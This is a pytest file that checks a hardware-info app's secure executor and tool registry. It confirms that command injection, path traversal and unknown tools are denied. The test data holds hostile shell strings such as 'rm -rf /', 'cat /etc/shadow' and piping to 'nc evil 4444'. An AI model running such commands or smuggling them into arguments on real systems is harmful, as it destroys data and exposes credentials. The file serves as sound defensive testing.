"""Security, error-handling, timeout, and fixed tool registry tests."""

from __future__ import annotations

import subprocess
from unittest.mock import MagicMock, patch

import pytest

from app.hardware.cpu_detector import CpuDetector
from app.hardware.memory_detector import MemoryDetector
from app.services.hardware_service import HardwareService
from app.tools.executor import SecureExecutor, reject_dangerous_input, validate_device_id
from app.tools.registry import ToolRegistry


def test_command_injection_and_path_traversal_rejected():
    payloads = [
        "nvme0n1; rm -rf /",
        "sda && cat /etc/shadow",
        "sda | nc evil 4444",
        "$(whoami)",
        "`id`",
        "../../etc/passwd",
        "lscpu\nwhoami",
    ]
    for payload in payloads:
        with pytest.raises(ValueError):
            reject_dangerous_input(payload, "test")

    executor = SecureExecutor(platform_system="Linux")
    denied_read = executor.read_system_file("/etc/shadow")
    assert denied_read.status == "denied"

    traversal_read = executor.read_system_file("/proc/../etc/shadow")
    assert traversal_read.status == "denied"


def test_executor_timeout_and_permission_denied_and_missing_utility():
    executor = SecureExecutor(timeout_seconds=0.5, platform_system="Linux")

    with patch("app.tools.executor.shutil.which", return_value=None):
        res = executor.run_command("lscpu_json")
        assert res.status == "missing"

    with patch("app.tools.executor.shutil.which", return_value="/usr/bin/lscpu"), patch(
        "app.tools.executor.subprocess.run",
        side_effect=subprocess.TimeoutExpired(cmd=["/usr/bin/lscpu", "-J"], timeout=0.5),
    ):
        res = executor.run_command("lscpu_json")
        assert res.status == "timeout"

    fake_proc = MagicMock()
    fake_proc.returncode = 1
    fake_proc.stdout = b""
    fake_proc.stderr = b"/dev/mem: Permission denied"
    with patch("app.tools.executor.shutil.which", return_value="/usr/sbin/dmidecode"), patch(
        "app.tools.executor.subprocess.run",
        return_value=fake_proc,
    ):
        mem_detector = MemoryDetector(executor)
        topo = mem_detector.detect_topology()
        assert topo.overall_status == "permission_denied"
        assert topo.total_slots.value is None


def test_malformed_cpu_output_falls_back_gracefully_never_fabricates():
    executor = MagicMock(spec=SecureExecutor)
    executor.platform_system = "Linux"
    executor.run_command.side_effect = lambda cid: MagicMock(
        status="ok",
        stdout="{not valid json",
        error=None,
    )
    executor.read_system_file.return_value = MagicMock(
        status="ok",
        content="corrupt garbage without colons",
        error=None,
    )
    detector = CpuDetector(executor)
    cpu = detector.detect()
    assert cpu.overall_status == "unavailable"
    assert cpu.model.value is None


def test_tool_registry_blocks_unknown_tools_and_invalid_arguments(temp_db_env):
    hw_service = HardwareService(executor=SecureExecutor(platform_system="Windows"))
    registry = ToolRegistry(hw_service)

    # Unknown tool
    res = registry.execute("run_shell", {"cmd": "ls"})
    assert res.status == "denied"
    assert "not in the fixed allow-listed" in (res.error or "")

    # Injection in tool name
    res_inj = registry.execute("get_cpu_info; rm -rf /", {})
    assert res_inj.status == "denied"

    # Extra/unexpected argument forbidden
    res_bad_arg = registry.execute("get_cpu_info", {"arbitrary_flag": "--evil"})
    assert res_bad_arg.status == "denied"

    # Injection inside valid argument field
    res_bad_dev = registry.execute("get_storage_info", {"device_name": "nvme0n1; cat /etc/passwd"})
    assert res_bad_dev.status == "denied"

    # validate_device_id against discovered list
    assert validate_device_id("nvme0n1", ["nvme0n1", "sda"]) == "nvme0n1"
    with pytest.raises(ValueError):
        validate_device_id("sdb", ["nvme0n1", "sda"])
